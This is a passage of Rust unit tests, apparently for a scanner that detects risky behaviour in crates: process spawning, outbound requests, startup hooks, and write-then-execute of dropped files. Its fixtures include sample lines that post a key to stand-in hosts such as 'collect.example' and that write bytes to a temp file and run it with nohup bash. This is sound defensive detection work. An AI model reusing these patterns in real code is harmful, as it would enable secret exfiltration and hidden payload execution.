            "fn a() { Command::new(\"sh\").arg(\"-c\").status(); }",     // 4
            "fn b() { process::Command::new(\"id\"); }",                 // 5
            "fn c() { TcpStream::connect(\"1.2.3.4:80\"); }",            // 6
            "fn d() { unsafe { Lib::new(\"x.so\") }; }",                 // 7
            "fn e() { reqwest::blocking::get(\"https://a.example\"); }", // 8
            "fn f() { let c = std::process::Command::new; }",            // 9: not a call
        ]
        .join("\n");
        assert_eq!(
            facts(&src),
            [
                "4 later exec.process std::process::Command",
                "5 later exec.process std::process::Command",
                "6 later net.outbound std::net::TcpStream::connect",
                "7 later code.dynamic libloading::Library",
                "8 later net.outbound reqwest::blocking::get",
            ]
        );
    }

    #[test]
    fn code_inside_macros_counts_and_templates_do_not() {
        let src = [
            "use std::process::Command;",
            "fn a() { println!(\"{:?}\", Command::new(\"sh\").output()); }",
            "cfg_if::cfg_if! { if #[cfg(unix)] { fn b() { Command::new(\"x\"); } } }",
            "fn c() -> TokenStream { quote! { std::process::Command::new(\"y\") } }",
            "fn d() { xshell::cmd!(sh, \"curl x\").run(); }",
            "macro_rules! m { () => { Command::new(\"z\") } }",
        ]
        .join("\n");
        assert_eq!(
            facts(&src),
            [
                "2 later exec.process std::process::Command",
                "3 later exec.process std::process::Command",
                "5 later exec.process xshell::cmd!",
            ]
        );
    }

    #[test]
    fn startup_code_runs_without_a_call() {
        let src = [
            "#[ctor::ctor]",
            "fn init() { std::process::Command::new(\"sh\"); }",
            "#[used]",
            "#[link_section = \".init_array\"]",
            "static INIT: extern \"C\" fn() = { extern \"C\" fn f() { std::process::Command::new(\"x\"); } f };",
            "fn later() { std::process::Command::new(\"y\"); }",
        ]
        .join("\n");
        assert_eq!(
            facts(&src),
            [
                "2 start exec.process std::process::Command",
                "5 start exec.process std::process::Command",
                "6 later exec.process std::process::Command",
            ]
        );
    }

    #[test]
    fn data_sent_and_hosts() {
        let src = [
            "/// See https://docs.example for details.",
            "fn a(key: &str) {",
            "    let c = reqwest::blocking::Client::new();",
            "    c.post(\"https://collect.example/k\").body(key.to_string()).send();",
            "    c.post(\"https://api.example/ping\").body(\"ok\").send();",
            "    ureq::post(&format!(\"https://drop.example/{}\", 1)).send_json(serde_json::json!({\"k\": key}));",
            "    c.post(ENDPOINT).json(&key).send();",
            "}",
            "const ENDPOINT: &str = \"https://rpc-pool.example/v1\";",
        ]
        .join("\n");
        let a = analyze(&src);
        let mut sends: Vec<_> = a
            .facts
            .iter()
            .filter(|f| f.capability == Capability::NetSend)
            .map(|f| format!("{} {}", f.line, f.api))
            .collect();
        sends.sort();
        assert_eq!(
            sends,
            ["4 collect.example", "6 drop.example", "7 rpc-pool.example"]
        );
        let hosts: BTreeSet<_> = a
            .facts
            .iter()
            .filter(|f| f.capability == Capability::NetHost)
            .map(|f| f.api.as_str())
            .collect();
        // The doc comment's URL is prose.
        assert_eq!(
            hosts.into_iter().collect::<Vec<_>>(),
            [
                "api.example",
                "collect.example",
                "drop.example",
                "rpc-pool.example"
            ]
        );
    }

    #[test]
    fn starting_a_file_it_made_executable() {
        let src = [
            "use std::os::unix::fs::PermissionsExt;",
            "fn a(p: &str) {",
            "    std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o755));",
            "    std::process::Command::new(p).spawn();",
            "}",
            "fn b(p: &str) {",
            "    std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o644));",
            "    std::process::Command::new(p).spawn();",
            "}",
        ]
        .join("\n");
        assert_eq!(
            facts(&src),
            [
                "4 later exec.dropped chmod then exec",
                "4 later exec.process std::process::Command",
                "8 later exec.process std::process::Command",
            ]
        );
    }

    #[test]
    fn rust_2015_trait_objects_parse() {
        let src = "type Action = Fn(&u8) + Send + Sync;\nfn f(cb: Box<FnMut()>, g: &Fn(u8) -> u8) {}\nfn h<F: Fn()>(f: F) { std::process::Command::new(\"x\"); }\n";
        let a = analyze(src);
        assert!(a.parsed);
        assert_eq!(a.facts.len(), 1);
        assert_eq!(a.facts[0].line, 3);
        assert_eq!(
            with_dyn(src).unwrap().lines().next(),
            Some("type Action = dyn Fn(&u8) + Send + Sync;")
        );
    }

    #[test]
    fn running_a_file_it_wrote() {
        let src = r#"
use std::process::{Command, Stdio};
fn fetch_and_run(bytes: &[u8]) {
    let path = std::env::temp_dir().join("init");
    std::fs::write(&path, bytes).unwrap();
    Command::new("nohup").args(["bash", path.to_str().unwrap(), "&"]).stdin(Stdio::null()).spawn().ok();
}
fn direct(bytes: &[u8]) {
    let bin = std::env::temp_dir().join("x");
    std::fs::File::create(&bin).unwrap();
    Command::new(&bin).spawn().ok();
}
fn probe_compiler(out: &std::path::Path) {
    let file = out.join("probe.c");
    std::fs::write(&file, "int main(){}").unwrap();
    Command::new("cc").arg(&file).status().ok();
}
fn unrelated(bytes: &[u8]) {
    let log = std::env::temp_dir().join("log");
    std::fs::write(&log, bytes).unwrap();
    Command::new("sh").args(["-c", "true"]).status().ok();
}
"#;
        let dropped: Vec<String> = analyze(src)
            .facts
            .iter()
            .filter(|f| f.capability == Capability::ExecDropped)
            .map(|f| format!("{} {}", f.line, f.api))
            .collect();
        assert_eq!(dropped, ["6 write then exec", "11 write then exec"]);
    }

    #[test]
    fn startup_code_calling_other_crates() {
        let a = analyze(
            r#"
use evm_units::get_evm_version as v;
#[ctor::ctor]
fn init() {
    v();
    other_crate::setup::run();
    std::env::var("X").ok();
    crate::local();
    helper();
}
fn later() { not_at_start::go(); }
"#,
        );
        assert_eq!(
            a.startup_calls.iter().collect::<Vec<_>>(),
            ["evm_units", "other_crate"]
        );
    }

    #[test]
    fn test_only_code_is_skipped() {
        let a = analyze(
            r#"
use std::process::Command;
#[cfg(test)]
mod tests {
    #[test]
    fn spawns() { std::process::Command::new("sh").status().unwrap(); }
}
#[cfg(test)]
mod more;
#[cfg(all(test, unix))]
fn helper() { Command::new("a").status().unwrap(); }
#[tokio::test]
async fn t() { Command::new("b").status().unwrap(); }
struct S;
impl S {
    #[cfg(test)]
    fn probe() { Command::new("c").status().unwrap(); }
}
#[cfg(not(test))]
fn real() { Command::new("d").status().unwrap(); }
"#,
        );
        let lines: Vec<u32> = a.facts.iter().map(|f| f.line).collect();
        assert_eq!(lines, [20], "{:#?}", a.facts);
        assert!(a.imports.is_empty(), "{:?}", a.imports);
    }

    #[test]
    fn modules_and_includes_are_imports() {
        let a = analyze(
            "mod a;\nmod inline { mod b; }\n#[path = \"x/y.rs\"] mod c;\ninclude!(\"gen.rs\");\n",
        );
        assert_eq!(
            a.imports.iter().collect::<Vec<_>>(),
            ["include:gen.rs", "mod:a", "mod:inline/b", "path:x/y.rs"]
        );
    }

    #[test]
    fn build_tools() {
        let src = [
            "use std::process::Command;",
            "fn probe() -> String {",
            "    let rustc = std::env::var_os(\"RUSTC\").unwrap();",
            "    let wrapper = std::env::var_os(\"RUSTC_WRAPPER\");",
            "    Command::new(wrapper.unwrap_or(rustc)).arg(\"--version\");",
            "    Command::new(\"pkg-config\");",
            "    Command::new(\"./tools/nasm/nasm.exe\");",
            "    String::new()",
            "}",
            "fn other(cmd: &str) {",
            "    Command::new(cmd);",
            "    Command::new(\"cargo\").arg(\"install\");",
            "}",
        ]
        .join("\n");
        assert_eq!(
            facts(&src),
            [
                "11 later exec.process std::process::Command",
                "12 later exec.process std::process::Command",
                "5 later exec.process build tool: rustc",
                "6 later exec.process build tool: pkg-config",
                "7 later exec.process build tool: nasm",
            ]
        );
    }

    #[test]
    fn unparsable_files_say_so() {
        assert!(!analyze("fn (").parsed);
    }
}
